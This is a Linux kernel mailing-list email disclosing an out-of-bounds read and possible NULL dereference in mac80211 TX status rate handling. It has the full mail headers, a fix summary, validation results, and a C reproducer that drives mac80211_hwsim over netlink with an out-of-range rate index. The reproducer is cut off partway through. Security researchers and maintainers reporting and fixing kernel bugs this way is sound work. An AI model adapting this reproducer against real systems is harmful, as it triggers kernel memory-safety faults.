Authentication-Results: smtp.subspace.kernel.org; arc=none smtp.remote-ip=74.125.82.46
ARC-Seal: i=1; d=subspace.kernel.org; s=arc20261015; a=rsa-sha256; cv=none;
	t=1798167567;
	b=dFro8XAaeoXqMiEnfJttilHtXtP1mMcRcG5BDCnU3n27fNEr+hxtEhXaOhdwBaHXL2/f
	 LUGK1T5ekVS7Cny4xYi5NldULQ2gxgyIIoJ4B9XCZqvNdl4TTaQmyYkVnD+WTXfQ0Dm6A
	 Qy8PCEl5TJnsOUNOpmfdkRL5jm8VIEV0689J+euNkt1OzCE5qr9j3/KJv3l9cuT5VLdo9
	 UGcVZr7XXoLxNSijDxbdw4vMfCSvdT4GNSNP5dd26drUK8idcKtE9T/AtNWMoMrIr8iGc
	 13T/XjQNOshMQdkiSaSqs7nlsrNrorwMv0PowxQyVYEcgKvercuopuen4hyMSSB/KGw==
ARC-Message-Signature: i=1; d=subspace.kernel.org; s=arc20261015;
	a=rsa-sha256; c=relaxed/relaxed; t=1798167567;
	h=DMARC-Filter:Received:DKIM-Signature:X-Google-DKIM-Signature:
	 X-Gm-Message-State:X-Gm-Gg:X-Received:Received:From:To:Cc:Subject:
	 Date:Message-ID:X-Mailer:MIME-Version:Content-Transfer-Encoding;
	bh=W4+PBjD8guQSR9Qm6P+Ht2zU9Zl7ffyFUf+HYAoCwD4=;
	b=ZhpT56CYfy/DMpgbkNlVtrAw/339cXCTEOUk9Zh4xFqbjZE6zxDCqiqAKEm5GtknSN78
	 efx0sezWwBH6893gZ8/L3XuFNPV5tfp4fbVyvU2SjKvbMRH/1xbHKXMox0rhto3guONz7
	 V2EH67XQ6UACmY7iGQsk8V9hIrfEoEWBdA5nyn2T9NMnFoUn7mwD+5N8alRFYVLY/jPx+
	 gbnUrW4qrgLhRk9ylhE3MGjBzFFBLKAj5ia1HwJIGmQ0GFl9d+WRwckA54QZk54Lhn9cw
	 r6vSuoxnZXHmHZE70LqrLkpJHJpjdsDnA7Y5heW03JlhgHEr0cz+LcNRGI/t5BUe2mQ==
ARC-Authentication-Results: i=1; smtp.subspace.kernel.org; 
	dmarc=pass header.from=nebusec.ai;
	spf=pass smtp.mailfrom=nebusec.ai;
	dkim=pass header.d=nebusec.ai header.i=@nebusec.ai header.a=rsa-sha256 header.s=google header.b=qyfgVU3H;
	arc=none smtp.remote-ip=74.125.82.46
Received: from mail-dl1-f46.google.com (mail-dl1-f46.google.com [74.125.82.46])
	(using TLSv1.3 with cipher TLS_AES_128_GCM_SHA256 (128/128 bits)
	 key-exchange X25519 server-signature ECDSA (prime256v1) server-digest SHA256)
	(No client certificate requested)
	by smtp.subspace.kernel.org (Postfix) with ESMTPS id BA2E0606A31A
	for <linux-wireless@vger.kernel.org>; Fri, 25 Dec 2026 02:59:26 +0000 (UTC)
DMARC-Filter: OpenDMARC Filter v1.4.2 smtp.subspace.kernel.org BA2E0606A31A
Authentication-Results: smtp.subspace.kernel.org; dmarc=pass (p=quarantine dis=none) header.from=nebusec.ai
Authentication-Results: smtp.subspace.kernel.org; spf=pass smtp.mailfrom=nebusec.ai
Authentication-Results: smtp.subspace.kernel.org;
	dkim=pass (2048-bit key, unprotected) header.d=nebusec.ai header.i=@nebusec.ai header.a=rsa-sha256 header.s=google header.b=qyfgVU3H
Received: by mail-dl1-f46.google.com with SMTP id a92af1059eb24-1a3c08d6928so3621550c88.0
        for <linux-wireless@vger.kernel.org>; Thu, 24 Dec 2026 18:59:26 -0800 (PST)
DKIM-Signature: v=1; a=rsa-sha256; c=relaxed/relaxed;
        d=nebusec.ai; s=google; t=1798167566; x=1798772366; darn=vger.kernel.org;
        h=content-transfer-encoding:mime-version:message-id:date:subject:cc
         :to:from:from:to:cc:subject:date:message-id:reply-to:content-type;
        bh=W4+PBjD8guQSR9Qm6P+Ht2zU9Zl7ffyFUf+HYAoCwD4=;
        b=qyfgVU3HB6U/4huZmo3wrHEaXKeNWiDXhsAFTOoJGmCX/g/DXpB7i9E3vj9U6Nl8+i
         ZMsSQvXm0o21vwEX3yjeP8WVIy8HIvyXpWxrQ22hqa84B2hxgBJYi4CfEDH2u0GOVeC2
         GV+reS0FcyAqkgO0hOs7S0A5Y2YE1PHIxVzpv8Bt2g3HuRJiR2F7oKyhtTefqr9FgbCN
         yh5qX+OU657uJmxnZVF66bSROpivUhb7Ct1uRs1VVJ6LfN/c8iUGzVuH7Zp+bN3+IkTe
         k4QBoCCqvg2e24/gWi/TxQEhJZO9LEcxYQgSzU67/FQxgZ6N8uaT/1YkBAb0tcEC80FD
         FcVw==
X-Google-DKIM-Signature: v=1; a=rsa-sha256; c=relaxed/relaxed;
        d=1e100.net; s=20260707; t=1798167566; x=1798772366;
        h=content-transfer-encoding:mime-version:message-id:date:subject:cc
         :to:from:x-gm-gg:x-gm-message-state:from:to:cc:subject:date
         :message-id:reply-to:content-type;
        bh=W4+PBjD8guQSR9Qm6P+Ht2zU9Zl7ffyFUf+HYAoCwD4=;
        b=tk6T3W4Wb+XDwxRaag9wVwSQY9HJPOr/U+h2fLT+nQSCnAuwk+QxDjte4zdUZ/ng1p
         TEcW3NY0u1HK5oh5vQ+/4y5ZVQgmo8Z2uKa+U32+TohDK3Jt7UWcS1HZNMqmSz5gIGog
         CoOOMKFu6oy2qDIssYEgWgXyhyhIW7/HQwOX80meJhR6TFP/z8kk45esqCh3NfahPmSC
         1SszEan8eOjlDItxb53PLsGin+WX+XYC65UblUuicTrH6J8Ma2EllrNrP46OGitb8Aaj
         LSpi1rW5BoIwdOoEXtb7kFKfr0FyelH7yfcAiqQTQOaR0AWP4BW7u9eNWinAmf6sGsZL
         wiRg==
X-Gm-Message-State: AB4q+uFOa6S2+vMm1ivkAilzVqbQeoL8mOy0OqqKqzI0Iw21C2Cr2/79
	DpH4phlMOm3Wrb3tYDd9fMoAnsR1Z/3OTwhajdlSzCClwI6MVtXcb10QKib785zt8SnmwZFsLmZ
	wH/6irg==
X-Gm-Gg: AZFdTZfiZret/cjkRXwBXSKsO4UfV7gcltc1aR4QMD382bcUXTY9x5b6b5WZmMRKjgc
	LmmjdRMwr/SDz+PrRGOtrG9YiRmnKUGU1DxL1WkPsxqmwtpSnod4rqTWnnG/cVsbzsd6KjnPgPs
	9qeMS+8EqJOfc02rTJFvI0AxcdR6tfHU+VIqivQIC5Q/AyZ0aK0exXvQTph30XeX36rsoWwNvIQ
	gaOL6c6widNTb2ehe05o1r/4/8L+Fm4BZhazqS7419FT43RPiw5LVuihThzMmIcI+OrIDsz348W
	7BrrdAfcBQchd18qZLWb7i1DTfxHBGAbTisuqL84tRCu5SimbP2H7nPGPF9P4mrlcPFNH5MvKRP
	OJZprc7ZPcFpZXWsvw/hFbwc2a6yfg20fFOcOTNfFdb4f+0c2jjAatJGeBiYAoVihh6405AQASW
	ucuSJGvMji9GIDkv38Xiyw3x8zJvHx+jNX0NBf6mKgh03+GM4X++6OB13R59nko0BBQxNRiejX2
	viyxdbnkokhl2ljA4D/ZLqcWy/q+C7C/Xv8bgJ8ORuq7Eqx1z07isKWDQcy17bPBYrGVDS1pHCR
	a3W/HAdrEbbCvts+pE+fM3rMea2N2S6p7l8MCKDZ8TAviof5Y7MSoaw92Yapug==
X-Received: by 2002:a05:7023:e4b:10b0:1b6:2faf:17bc with SMTP id a92af1059eb24-1c9b6883ca8mr9604003c88.15.1798167565417;
        Thu, 24 Dec 2026 18:59:25 -0800 (PST)
Received: from enjou-Legion-Y7000P-2019 ([179.255.149.186])
        by smtp.gmail.com with ESMTPSA id a92af1059eb24-1c16074af22sm53955687c88.14.2026.12.24.18.59.22
        (version=TLS1_3 cipher=TLS_AES_256_GCM_SHA384 bits=256/256);
        Thu, 24 Dec 2026 18:59:24 -0800 (PST)
From: Ren Wei <weir@nebusec.ai>
To: linux-wireless@vger.kernel.org
Cc: johannes@sipsolutions.net,
	nbd@openwrt.org,
	linville@tuxdriver.com,
	vega@nebusec.ai,
	sashiko-bot@kernel.org,
	rakukuip@gmail.com,
	weir@nebusec.ai
Subject: [PATCH wireless 0/1] wifi: mac80211: validate TX status rate index
Date: Fri, 25 Dec 2026 10:59:19 +0800
Message-ID: <cover.1798027568.git.rakukuip@gmail.com>
X-Mailer: git-send-email 2.53.0
X-Mailing-List: linux-wireless@vger.kernel.org
List-Id: <linux-wireless.vger.kernel.org>
List-Post: <mailto:linux-wireless@vger.kernel.org>
List-Help: <mailto:linux-wireless+help@vger.kernel.org>
List-Subscribe: <mailto:linux-wireless+subscribe@vger.kernel.org>
List-Unsubscribe: <mailto:linux-wireless+unsubscribe@vger.kernel.org>
List-Owner: <mailto:linux-wireless+owner@vger.kernel.org>
Precedence: list
MIME-Version: 1.0
Content-Transfer-Encoding: 8bit

From: Luxiao Xu <rakukuip@gmail.com>

Hi Linux kernel maintainers,

We found and validated an out-of-bounds read and potential NULL pointer
dereference in net/mac80211/ affecting legacy TX status rate index
validation and consumers. On builds with mac80211_hwsim enabled, the
path is reachable by root via the HWSIM_CMD_REGISTER /
HWSIM_CMD_TX_INFO_FRAME generic netlink interface.

This bug is tracked at: https://bugtracker.nebusec.ai/f/5131

---- details below ----

Bug details:

1. ieee80211_tx_status_drop_invalid_rates() in net/mac80211/status.c
   validates HT and VHT rate indices via
   ieee80211_tx_status_tx_rate_valid(), but unconditionally accepts all
   non-negative legacy rate indices. An out-of-range legacy rate index
   (e.g., idx=12 on 2.4 GHz mac80211_hwsim, which has 12 legacy rates
   0..11) therefore remains valid in info->status.rates[] and
   propagates into sta->deflink.tx_stats.last_rate and other consumers.

2. In ieee80211_add_tx_radiotap_header(), when status_rate is NULL and
   info->status.rates[0] does not use HT/VHT MCS flags, mac80211 checks
   info->band < NUM_NL80211_BANDS and info->status.rates[0].idx >= 0,
   then reads:

       sband = local->hw.wiphy->bands[info->band];
       legacy_rate =
           sband->bitrates[info->status.rates[0].idx].bitrate;

   Because info->band is not valid for MLD transmissions and may point
   to an unpopulated band (sband == NULL) or a band with fewer legacy
   rates than rates[0].idx (including 60 GHz or S1G with n_bitrates ==
   0), malformed or mismatched metadata can trigger a NULL pointer
   dereference or out-of-bounds read into IEEE80211_RADIOTAP_RATE.

3. Similarly, sta_set_rate_info_tx() in net/mac80211/cfg.c indexes
   sband->bitrates[rate->idx] without checking rate->idx against
   sband->n_bitrates, and leaves rinfo->legacy uninitialized when sband
   or sband->bitrates is absent.

Fix summary:

- Add ieee80211_tx_status_max_bitrates() and pass its bound into
  ieee80211_tx_status_tx_rate_valid() so
  ieee80211_tx_status_drop_invalid_rates() drops legacy
  ieee80211_tx_rate entries >= wiphy->bands[info->band]->n_bitrates for
  non-MLD frames (or >= the max n_bitrates across populated wiphy bands
  when info->band is unusable, e.g. MLD, NUM_NL80211_BANDS, or drivers
  leaving info->band unset on 5 GHz-only devices, without reading mutable
  chanctx state that can shift across CSA).
- Guard the fallback legacy-rate lookup in
  ieee80211_add_tx_radiotap_header() with
  `if (sband && info->status.rates[0].idx < sband->n_bitrates)` (covering
  the direct ieee80211_beacon_get_tim() caller and MLD info->band
  mismatches).
- Guard sband->bitrates[rate->idx] in sta_set_rate_info_tx() with
  `rate->idx >= 0 && rate->idx < sband->n_bitrates` and set
  `rinfo->legacy = 0` in the fallback path.

Testing & Validation:

Validated on an x86_64 QEMU guest (2 GB RAM, 2 vCPUs, KASAN=y, UBSAN=y,
LOCKDEP=y) with CONFIG_MAC80211=y, CONFIG_MAC80211_HWSIM=y,
CONFIG_CFG80211=y, CONFIG_PACKET=y, CONFIG_USER_NS=y:

1. Pre-fix reproduction on wireless/main (08d0d57c8b4e):
   tx_status_rate_present=1
   tx_status_rate_byte=77
   tx_status_txflags=0x0000
   tx_status_retries=0
   RESULT=triggered

2. Post-fix verification on patched kernel:
   - Reproducer (idx=12):
     tx_status_rate_present=0
     tx_status_rate_byte=0
     tx_status_txflags=0x0000
     tx_status_retries=0
   - Functional & boundary suite (test_tx_radiotap):
     PASS idx=0: saw_rate=1 rate=2 retries=0 txflags=0x0000
     PASS idx=3: saw_rate=1 rate=22 retries=1 txflags=0x0000
     PASS idx=4: saw_rate=1 rate=12 retries=0 txflags=0x0000
     PASS idx=11: saw_rate=1 rate=108 retries=0 txflags=0x0000
     PASS idx=12: saw_rate=0 rate=0 retries=0 txflags=0x0000
     PASS idx=127: saw_rate=0 rate=0 retries=0 txflags=0x0000
     PASS idx=-1: saw_rate=0 rate=0 retries=0 txflags=0x0000
     ALL FUNCTIONAL TESTS PASSED
   - Zero KASAN, UBSAN, or Lockdep warnings in dmesg under
     panic_on_warn=1.

Reproducer:

    gcc -O2 -Wall -Wextra -o poc poc.c
    iw phy phy0 interface add mon0 type monitor flags none
    ip link set mon0 up
    iw dev mon0 set channel 1 HT20
    ./poc

------BEGIN poc.c------
#define _GNU_SOURCE
#include <arpa/inet.h>
#include <endian.h>
#include <errno.h>
#include <fcntl.h>
#include <linux/genetlink.h>
#include <linux/if_packet.h>
#include <linux/netlink.h>
#include <net/ethernet.h>
#include <net/if.h>
#include <poll.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/socket.h>
#include <sys/types.h>
#include <time.h>
#include <unistd.h>

#define ARRAY_SIZE(x) (sizeof(x) / sizeof((x)[0]))

#define CTRL_CMD_GETFAMILY 3
#define CTRL_ATTR_FAMILY_ID 1
#define CTRL_ATTR_FAMILY_NAME 2
#define CTRL_ATTR_MCAST_GROUPS 7
#define CTRL_ATTR_MCAST_GRP_NAME 1
#define CTRL_ATTR_MCAST_GRP_ID 2

#define MAC80211_HWSIM_FAMILY_NAME "MAC80211_HWSIM"
#define IW_BIN "/usr/sbin/iw"
#define IP_BIN "/usr/sbin/ip"

enum {
	IEEE80211_RADIOTAP_TSFT = 0,
	IEEE80211_RADIOTAP_FLAGS = 1,
	IEEE80211_RADIOTAP_RATE = 2,
	IEEE80211_RADIOTAP_CHANNEL = 3,
	IEEE80211_RADIOTAP_FHSS = 4,
	IEEE80211_RADIOTAP_DBM_ANTSIGNAL = 5,
	IEEE80211_RADIOTAP_DBM_ANTNOISE = 6,
	IEEE80211_RADIOTAP_LOCK_QUALITY = 7,
	IEEE80211_RADIOTAP_TX_ATTENUATION = 8,
	IEEE80211_RADIOTAP_DB_TX_ATTENUATION = 9,
	IEEE80211_RADIOTAP_DBM_TX_POWER = 10,
	IEEE80211_RADIOTAP_ANTENNA = 11,
	IEEE80211_RADIOTAP_DB_ANTSIGNAL = 12,
	IEEE80211_RADIOTAP_DB_ANTNOISE = 13,
	IEEE80211_RADIOTAP_RX_FLAGS = 14,
	IEEE80211_RADIOTAP_TX_FLAGS = 15,
	IEEE80211_RADIOTAP_RTS_RETRIES = 16,
	IEEE80211_RADIOTAP_DATA_RETRIES = 17,
};

enum hwsim_commands {
	HWSIM_CMD_UNSPEC,
	HWSIM_CMD_REGISTER,
	HWSIM_CMD_FRAME,
	HWSIM_CMD_TX_INFO_FRAME,
	HWSIM_CMD_NEW_RADIO,
};

enum hwsim_attrs {
	HWSIM_ATTR_UNSPEC,
	HWSIM_ATTR_ADDR_RECEIVER,
	HWSIM_ATTR_ADDR_TRANSMITTER,
	HWSIM_ATTR_FRAME,
	HWSIM_ATTR_FLAGS,
	HWSIM_ATTR_RX_RATE,
	HWSIM_ATTR_SIGNAL,
	HWSIM_ATTR_TX_INFO,
	HWSIM_ATTR_COOKIE,
	HWSIM_ATTR_CHANNELS,
	HWSIM_ATTR_RADIO_ID,
	HWSIM_ATTR_REG_HINT_ALPHA2,
	HWSIM_ATTR_REG_CUSTOM_REG,
	HWSIM_ATTR_REG_STRICT_REG,
	HWSIM_ATTR_SUPPORT_P2P_DEVICE,
	HWSIM_ATTR_USE_CHANCTX,
	HWSIM_ATTR_DESTROY_RADIO_ON_CLOSE,
	HWSIM_ATTR_RADIO_NAME,
	HWSIM_ATTR_NO_VIF,
	HWSIM_ATTR_FREQ,
	HWSIM_ATTR_PAD,
	HWSIM_ATTR_TX_INFO_FLAGS,
};

enum hwsim_tx_control_flags {
	HWSIM_TX_CTL_REQ_TX_STATUS = 1U << 0,
	HWSIM_TX_CTL_NO_ACK = 1U << 1,
	HWSIM_TX_STAT_ACK = 1U << 2,
};

struct hwsim_tx_rate {
	int8_t idx;
	uint8_t count;
} __attribute__((packed));

struct ieee80211_radiotap_header_small {
	uint8_t it_version;
	uint8_t it_pad;
	uint16_t it_len;
	uint32_t it_present;
} __attribute__((packed));

struct deauth_frame {
	uint16_t frame_control;
	uint16_t duration;
	uint8_t addr1[6];
	uint8_t addr2[6];
	uint8_t addr3[6];
	uint16_t seq_ctrl;
	uint16_t reason;
} __attribute__((packed));

struct nl_ctx {
	int fd;
	uint32_t portid;
	uint32_t seq;
	uint16_t family_id;
	uint32_t config_mcgrp_id;
};

struct rx_result {
	uint8_t tx_addr[6];
	uint64_t cookie;
	uint32_t flags;
};

struct tx_status_result {
	int saw_rate;
	uint8_t rate;
	uint16_t txflags;
	uint8_t retries;
};

static void die(const char *msg)
{
	perror(msg);
	exit(1);
}

static uint16_t get_le16(const void *p)
{
	const uint8_t *b = p;

	return (uint16_t)b[0] | ((uint16_t)b[1] << 8);
}

static uint32_t get_le32(const void *p)
{
	const uint8_t *b = p;

	return (uint32_t)b[0] |
	       ((uint32_t)b[1] << 8) |
	       ((uint32_t)b[2] << 16) |
	       ((uint32_t)b[3] << 24);
}

static uint64_t get_le64(const void *p)
{
	const uint8_t *b = p;
	uint64_t v = 0;
	size_t i;

	for (i = 0; i < 8; i++)
		v |= (uint64_t)b[i] << (8 * i);
	return v;
}

static size_t nla_align(size_t len)
{
	return (len + 3U) & ~3U;
}

static struct nlattr *nla_next(struct nlattr *attr, int *remaining)
{
	int len = (int)nla_align(attr->nla_len);

	*remaining -= len;
	return (struct nlattr *)((char *)attr + len);
}

static int nla_ok(const struct nlattr *attr, int remaining)
{
	return remaining >= (int)sizeof(*attr) &&
	       attr->nla_len >= sizeof(*attr) &&
	       attr->nla_len <= remaining;
}

static void *nla_data(struct nlattr *attr)
{
	return (char *)attr + sizeof(*attr);
}

static size_t nlmsg_start(void *buf, uint16_t type, uint16_t flags,
			  uint32_t seq, uint32_t portid,
			  uint8_t cmd, uint8_t version)
{
	struct nlmsghdr *nlh = buf;
	struct genlmsghdr *ghdr;

	nlh->nlmsg_len = NLMSG_LENGTH(GENL_HDRLEN);
	nlh->nlmsg_type = type;
	nlh->nlmsg_flags = flags;
	nlh->nlmsg_seq = seq;
	nlh->nlmsg_pid = portid;

	ghdr = NLMSG_DATA(nlh);
	ghdr->cmd = cmd;
	ghdr->version = version;
	ghdr->reserved = 0;
	return NLMSG_ALIGN(nlh->nlmsg_len);
}

static void nlmsg_add_attr(void *buf, size_t *off, uint16_t type,
			   const void *data, uint16_t len)
{
	struct nlmsghdr *nlh = buf;
	struct nlattr *attr = (struct nlattr *)((char *)buf + *off);
	size_t total = nla_align(sizeof(*attr) + len);

	attr->nla_type = type;
	attr->nla_len = sizeof(*attr) + len;
	if (len && data)
		memcpy((char *)attr + sizeof(*attr), data, len);
	memset((char *)attr + sizeof(*attr) + len, 0,
	       total - sizeof(*attr) - len);
	*off += total;
	nlh->nlmsg_len = *off;
}

static void nlmsg_add_attr_u32(void *buf, size_t *off, uint16_t type, uint32_t v)
{
	nlmsg_add_attr(buf, off, type, &v, sizeof(v));
}

static void nlmsg_add_attr_u64(void *buf, size_t *off, uint16_t type, uint64_t v)
{
	nlmsg_add_attr(buf, off, type, &v, sizeof(v));
}

static void nlmsg_add_flag(void *buf, size_t *off, uint16_t type)
{
	nlmsg_add_attr(buf, off, type, NULL, 0);
}

static void nl_send(struct nl_ctx *ctx, void *buf, size_t len)
{
	struct sockaddr_nl nladdr = {
		.nl_family = AF_NETLINK,
	};
	struct iovec iov = {
		.iov_base = buf,
		.iov_len = len,
	};
	struct msghdr msg = {
		.msg_name = &nladdr,
		.msg_namelen = sizeof(nladdr),
		.msg_iov = &iov,
		.msg_iovlen = 1,
	};

	if (sendmsg(ctx->fd, &msg, 0) < 0)
		die("sendmsg(netlink)");
}

static int nl_recv_once(struct nl_ctx *ctx, void *buf, size_t len, int timeout_ms)
{
	struct pollfd pfd = {
		.fd = ctx->fd,
		.events = POLLIN,
	};
	int ret;

	ret = poll(&pfd, 1, timeout_ms);
	if (ret < 0)
		die("poll(netlink)");
	if (ret == 0)
		return 0;
	ret = recv(ctx->fd, buf, len, 0);
	if (ret < 0)
		die("recv(netlink)");
	return ret;
}

static void nl_expect_ack(struct nl_ctx *ctx, uint32_t seq)
{
	char buf[4096];
	int len;

	for (;;) {
		struct nlmsghdr *nlh;

		len = nl_recv_once(ctx, buf, sizeof(buf), 3000);
		if (len <= 0) {
			fprintf(stderr, "timed out waiting for netlink ack\n");
			exit(1);
		}
		for (nlh = (struct nlmsghdr *)buf; NLMSG_OK(nlh, len);
		     nlh = NLMSG_NEXT(nlh, len)) {
			struct nlmsgerr *err;

			if (nlh->nlmsg_seq != seq)
				continue;
			if (nlh->nlmsg_type != NLMSG_ERROR)
				continue;
			err = NLMSG_DATA(nlh);
			if (err->error) {
				errno = -err->error;
				die("netlink ack");
			}
			return;
		}
	}
}

static void nl_join_group(int fd, uint32_t group)
{
	int grp = (int)group;

	if (setsockopt(fd, SOL_NETLINK, NETLINK_ADD_MEMBERSHIP,
		       &grp, sizeof(grp)) < 0)
		die("setsockopt(NETLINK_ADD_MEMBERSHIP)");
}

static void resolve_family(struct nl_ctx *ctx, const char *name)
{
	char buf[4096];
	size_t off;
	uint32_t seq = ++ctx->seq;

	off = nlmsg_start(buf, GENL_ID_CTRL, NLM_F_REQUEST | NLM_F_ACK,
			  seq, ctx->portid, CTRL_CMD_GETFAMILY, 1);
	nlmsg_add_attr(buf, &off, CTRL_ATTR_FAMILY_NAME,
		       name, (uint16_t)(strlen(name) + 1));
	nl_send(ctx, buf, off);

	for (;;) {
		int len = nl_recv_once(ctx, buf, sizeof(buf), 3000);
		struct nlmsghdr *nlh;

		if (len <= 0) {
			fprintf(stderr, "timed out resolving family id\n");
			exit(1);
		}

		for (nlh = (struct nlmsghdr *)buf; NLMSG_OK(nlh, len);
		     nlh = NLMSG_NEXT(nlh, len)) {
			struct genlmsghdr *ghdr;
			struct nlattr *attr;
			int rem;

			if (nlh->nlmsg_seq != seq)
				continue;
			if (nlh->nlmsg_type == NLMSG_ERROR) {
				struct nlmsgerr *err = NLMSG_DATA(nlh);

				if (err->error) {
					errno = -err->error;
					die("resolve family");
				}
				continue;
			}

			ghdr = NLMSG_DATA(nlh);
			rem = nlh->nlmsg_len - NLMSG_LENGTH(GENL_HDRLEN);
			attr = (struct nlattr *)((char *)ghdr + GENL_HDRLEN);
			while (nla_ok(attr, rem)) {
				if (attr->nla_type == CTRL_ATTR_FAMILY_ID)
					ctx->family_id = get_le16(nla_data(attr));
				else if (attr->nla_type == CTRL_ATTR_MCAST_GROUPS) {
					struct nlattr *grp;
					int grem = attr->nla_len - sizeof(*attr);

					grp = (struct nlattr *)nla_data(attr);
					while (nla_ok(grp, grem)) {
						struct nlattr *ga;
						int garem = grp->nla_len - sizeof(*grp);
						const char *grp_name = NULL;
						uint32_t grp_id = 0;

						ga = (struct nlattr *)nla_data(grp);
						while (nla_ok(ga, garem)) {
							if (ga->nla_type == CTRL_ATTR_MCAST_GRP_NAME)
								grp_name = (const char *)nla_data(ga);
							else if (ga->nla_type == CTRL_ATTR_MCAST_GRP_ID)
								grp_id = get_le32(nla_data(ga));
							ga = nla_next(ga, &garem);
						}
						if (grp_name && strcmp(grp_name, "config") == 0)
							ctx->config_mcgrp_id = grp_id;
						grp = nla_next(grp, &grem);
					}
				}
					attr = nla_next(attr, &rem);
				}
				if (ctx->family_id)
					return;
		}
	}
}

static void nl_open(struct nl_ctx *ctx)
{
	struct sockaddr_nl addr = {
		.nl_family = AF_NETLINK,
	};
	socklen_t addrlen = sizeof(addr);

	memset(ctx, 0, sizeof(*ctx));
	ctx->fd = socket(AF_NETLINK, SOCK_RAW, NETLINK_GENERIC);
	if (ctx->fd < 0)
		die("socket(NETLINK_GENERIC)");
	if (bind(ctx->fd, (struct sockaddr *)&addr, sizeof(addr)) < 0)
		die("bind(netlink)");
	if (getsockname(ctx->fd, (struct sockaddr *)&addr, &addrlen) < 0)
		die("getsockname(netlink)");
	ctx->portid = addr.nl_pid;
	resolve_family(ctx, MAC80211_HWSIM_FAMILY_NAME);
	if (!ctx->family_id) {
		fprintf(stderr, "failed to resolve family id\n");
		exit(1);
	}
	if (ctx->config_mcgrp_id)
		nl_join_group(ctx->fd, ctx->config_mcgrp_id);
}

static void hwsim_register(struct nl_ctx *ctx)
{
	char buf[256];
	size_t off;
	uint32_t seq = ++ctx->seq;

	off = nlmsg_start(buf, ctx->family_id, NLM_F_REQUEST | NLM_F_ACK,
			  seq, ctx->portid, HWSIM_CMD_REGISTER, 1);
	nl_send(ctx, buf, off);
	nl_expect_ack(ctx, seq);
}

static uint32_t hwsim_new_radio(struct nl_ctx *ctx)
{
	char buf[512];
	size_t off;
	uint32_t seq = ++ctx->seq;

	off = nlmsg_start(buf, ctx->family_id, NLM_F_REQUEST | NLM_F_ACK,
			  seq, ctx->portid, HWSIM_CMD_NEW_RADIO, 1);
	nlmsg_add_flag(buf, &off, HWSIM_ATTR_DESTROY_RADIO_ON_CLOSE);
	nl_send(ctx, buf, off);

	for (;;) {
		int len = nl_recv_once(ctx, buf, sizeof(buf), 3000);
		struct nlmsghdr *nlh;

		if (len <= 0) {
			fprintf(stderr, "timed out waiting for new radio reply\n");
			exit(1);
		}

		for (nlh = (struct nlmsghdr *)buf; NLMSG_OK(nlh, len);
		     nlh = NLMSG_NEXT(nlh, len)) {
			if (nlh->nlmsg_seq != seq)
				goto maybe_mcast;
			if (nlh->nlmsg_type == NLMSG_ERROR) {
				struct nlmsgerr *err = NLMSG_DATA(nlh);

				if (err->error < 0) {
					errno = -err->error;
					die("HWSIM_CMD_NEW_RADIO");
				}
				continue;
			}

maybe_mcast:
			if (nlh->nlmsg_type == ctx->family_id) {
				struct genlmsghdr *ghdr = NLMSG_DATA(nlh);
				struct nlattr *attr;
				int rem;

				if (ghdr->cmd != HWSIM_CMD_NEW_RADIO)
					continue;
				rem = nlh->nlmsg_len - NLMSG_LENGTH(GENL_HDRLEN);
				attr = (struct nlattr *)((char *)ghdr + GENL_HDRLEN);
				while (nla_ok(attr, rem)) {
					if (attr->nla_type == HWSIM_ATTR_RADIO_ID)
						return get_le32(nla_data(attr));
					attr = nla_next(attr, &rem);
				}
			}
		}
	}
}

static int recv_hwsim_frame(struct nl_ctx *ctx, struct rx_result *out)
{
	char buf[8192];
	int len;

	for (;;) {
		struct nlmsghdr *nlh;

		len = nl_recv_once(ctx, buf, sizeof(buf), 5000);
		if (len <= 0)
			return 0;

		for (nlh = (struct nlmsghdr *)buf; NLMSG_OK(nlh, len);
		     nlh = NLMSG_NEXT(nlh, len)) {
			struct genlmsghdr *ghdr;
			struct nlattr *attr;
			int rem;

			if (nlh->nlmsg_type == NLMSG_ERROR) {
				struct nlmsgerr *err = NLMSG_DATA(nlh);

				if (err->error) {
					errno = -err->error;
					die("recv_hwsim_frame");
				}
				continue;
			}

			if (nlh->nlmsg_type != ctx->family_id)
				continue;

			ghdr = NLMSG_DATA(nlh);
			if (ghdr->cmd != HWSIM_CMD_FRAME)
				continue;

			memset(out, 0, sizeof(*out));
			rem = nlh->nlmsg_len - NLMSG_LENGTH(GENL_HDRLEN);
			attr = (struct nlattr *)((char *)ghdr + GENL_HDRLEN);
			while (nla_ok(attr, rem)) {
				switch (attr->nla_type) {
				case HWSIM_ATTR_ADDR_TRANSMITTER:
					memcpy(out->tx_addr, nla_data(attr), 6);
					break;
				case HWSIM_ATTR_COOKIE:
					out->cookie = get_le64(nla_data(attr));
					break;
				case HWSIM_ATTR_FLAGS:
					out->flags = get_le32(nla_data(attr));
					break;
				default:
					break;
				}
				attr = nla_next(attr, &rem);
			}

			if (out->cookie)
				return 1;
		}
	}
}

static void send_hwsim_status(struct nl_ctx *ctx, const struct rx_result *rx)
{
	char buf[512];
	size_t off;
	uint32_t flags = HWSIM_TX_STAT_ACK;
	uint32_t signal = 123;
	uint32_t seq = ++ctx->seq;
	struct hwsim_tx_rate rates[4];
	size_t i;

	for (i = 0; i < ARRAY_SIZE(rates); i++) {
		rates[i].idx = -1;
		rates[i].count = 0;
	}

	/*
	 * On 2.4 GHz hwsim there are 12 legacy rates (0..11). Reporting idx=12
	 * drives ieee80211_add_tx_radiotap_header() one element past sband->bitrates.
	 */
	rates[0].idx = 12;
	rates[0].count = 1;

	off = nlmsg_start(buf, ctx->family_id, NLM_F_REQUEST | NLM_F_ACK,
			  seq, ctx->portid, HWSIM_CMD_TX_INFO_FRAME, 1);
	nlmsg_add_attr(buf, &off, HWSIM_ATTR_ADDR_TRANSMITTER, rx->tx_addr, 6);
	nlmsg_add_attr_u32(buf, &off, HWSIM_ATTR_FLAGS, flags);
	nlmsg_add_attr_u64(buf, &off, HWSIM_ATTR_COOKIE, rx->cookie);
	nlmsg_add_attr_u32(buf, &off, HWSIM_ATTR_SIGNAL, signal);
	nlmsg_add_attr(buf, &off, HWSIM_ATTR_TX_INFO, rates, sizeof(rates));
	nl_send(ctx, buf, off);
	nl_expect_ack(ctx, seq);
}

static int open_packet_socket(const char *ifname)
{
	int fd;
	int ifindex;
	int one = 1;
	struct sockaddr_ll sll = {
		.sll_family = AF_PACKET,
		.sll_protocol = htons(ETH_P_ALL),
	};

	ifindex = if_nametoindex(ifname);
	if (!ifindex) {
		errno = ENODEV;
		die("if_nametoindex");
	}

	fd = socket(AF_PACKET, SOCK_RAW, htons(ETH_P_ALL));
	if (fd < 0)
